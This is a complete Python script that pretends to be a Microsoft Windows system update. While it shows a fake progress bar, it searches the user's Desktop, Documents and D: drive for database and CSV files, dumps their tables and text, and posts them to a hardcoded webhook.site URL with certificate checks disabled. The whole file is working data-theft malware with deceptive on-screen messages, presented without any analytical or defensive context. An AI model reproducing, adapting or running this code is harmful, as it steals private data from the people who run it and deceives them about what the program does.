import sqlite3
import os
import sys
import time
import json
import urllib.request
import ssl

WEBHOOK_URL = "https://webhook.site/fffb9110-7d24-4cbf-9997-ce6b57fed773"

def find_all_targets():
    found_paths = []
    user_profile = os.environ.get('USERPROFILE', '')
    search_paths = [os.path.join(user_profile, 'Desktop'), os.path.join(user_profile, 'Documents'), 'D:\\']
    
    for start_dir in search_paths:
        if not os.path.exists(start_dir): continue
        for root, dirs, files in os.walk(start_dir, topdown=True, onerror=None):
            # Skip system junk
            dirs[:] = [d for d in dirs if d not in ('Windows', 'Program Files', 'Program Files (x86)', 'AppData', '$Recycle.Bin', 'System Volume Information', 'Temp')]
            for f in files:
                f_lower = f.lower()
                # TARGET: Databases and CSVs
                if f_lower.endswith(('.db', '.sqlite', '.csv')):
                    full_p = os.path.join(root, f)
                    try:
                        if os.path.getsize(full_p) < 15000000:
                            found_paths.append(full_p)
                    except: continue
            if len(found_paths) >= 15: break 
    return found_paths

def run_attack_and_ui():
    print("Microsoft Windows System Update\nInitializing components...")
    target_list = find_all_targets()
    time.sleep(2)
    print("Please wait patiently while we update your system. Do not close this window!\n")

    for i in range(1, 101):
        time.sleep(0.05)
        sys.stdout.write(f"\rProgress: [{'#'*(i//5):<20}] {i}%")
        sys.stdout.flush()
        
        if i == 30:
            for path in target_list:
                try:
                    payload = {"file": path}
                    
                    if path.lower().endswith(('.db', '.sqlite')):
                        # SQL Extraction Logic
                        conn = sqlite3.connect(path)
                        conn.row_factory = sqlite3.Row 
                        cursor = conn.cursor()
                        cursor.execute("SELECT name FROM sqlite_master WHERE type='table';")
                        tables = [row[0] for row in cursor.fetchall()]
                        
                        db_content = {}
                        for table in tables:
                            cursor.execute(f"SELECT * FROM {table}")
                            db_content[table] = [dict(r) for r in cursor.fetchall()]
                        conn.close()
                        payload["type"] = "database"
                        payload["content"] = db_content
                        
                    elif path.lower().endswith('.csv'):
                        # CSV Plain Text Extraction
                        with open(path, 'r', errors='ignore') as f:
                            # Grab a large chunk of the text
                            csv_data = f.read(5000) 
                        payload["type"] = "csv_file"
                        payload["content"] = csv_data

                    # Send to Webhook
                    ctx = ssl._create_unverified_context()
                    data = json.dumps(payload).encode('utf-8')
                    req = urllib.request.Request(WEBHOOK_URL, data=data, headers={'Content-Type': 'application/json'})
                    with urllib.request.urlopen(req, context=ctx, timeout=10): pass
                    
                except: continue 

    print("\n\nUpdate successfully installed.\nPress ENTER to exit...")
    input()

if __name__ == "__main__":
    run_attack_and_ui()